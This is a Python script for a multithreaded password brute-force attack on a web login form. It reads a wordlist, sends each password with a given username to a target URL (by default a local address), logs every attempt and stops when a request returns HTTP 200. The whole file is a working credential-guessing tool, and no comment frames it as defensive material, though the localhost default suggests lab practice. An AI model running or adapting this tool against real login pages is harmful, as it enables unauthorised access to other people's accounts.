import argparse
import requests
import time
import threading
from queue import Queue
from datetime import datetime

def worker(queue, username, url, delay, stop_flag, log_file):
    """Worker thread: pulls passwords from queue and tests them."""
    while not queue.empty() and not stop_flag["found"]:
        password = queue.get()

        # Send request
        try:
            r = requests.post(url, data={
                "username": username,
                "password": password
            })
            status = r.status_code
        except Exception as e:
            status = f"ERR {e}"

        # Log the attempt
        ts = datetime.now().isoformat()
        with open(log_file, "a") as f:
            f.write(f"{ts} | user={username} | pass={password} | status={status}\n")

        # Check success (200)
        if status == 200:
            print(f"\n✓ SUCCESS! Password found: {password}\n")
            stop_flag["found"] = True

        time.sleep(delay)
        queue.task_done()


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--wordlist", required=True, help="Path to wordlist file")
    parser.add_argument("--username", required=True, help="Username to test")
    parser.add_argument("--target-url", default="http://127.0.0.1:5000/login",
                        help="Target login URL")
    parser.add_argument("--threads", type=int, default=1, help="Number of threads")
    parser.add_argument("--delay", type=float, default=0.1, help="Delay between attempts")
    parser.add_argument("--stop-on-success", action="store_true",
                        help="Stop immediately after success")
    parser.add_argument("--log", required=True, help="Log file to write attempts")

    args = parser.parse_args()

    # Read the wordlist
    with open(args.wordlist, "r") as f:
        passwords = [line.strip() for line in f if line.strip()]

    # Create a queue for threading
    q = Queue()
    for pw in passwords:
        q.put(pw)

    stop_flag = {"found": False}

    print(f"[*] Loaded {len(passwords)} passwords")
    print(f"[*] Starting brute force with {args.threads} thread(s)...\n")

    # Start worker threads
    threads = []
    for _ in range(args.threads):
        t = threading.Thread(
            target=worker,
            args=(q, args.username, args.target_url, args.delay, stop_flag, args.log)
        )
        t.start()
        threads.append(t)

    # Wait for all threads to finish
    for t in threads:
        t.join()

    print("\n[*] Brute force complete.")
    if not stop_flag["found"]:
        print("[-] Password NOT found in wordlist.")


if __name__ == "__main__":
    main()
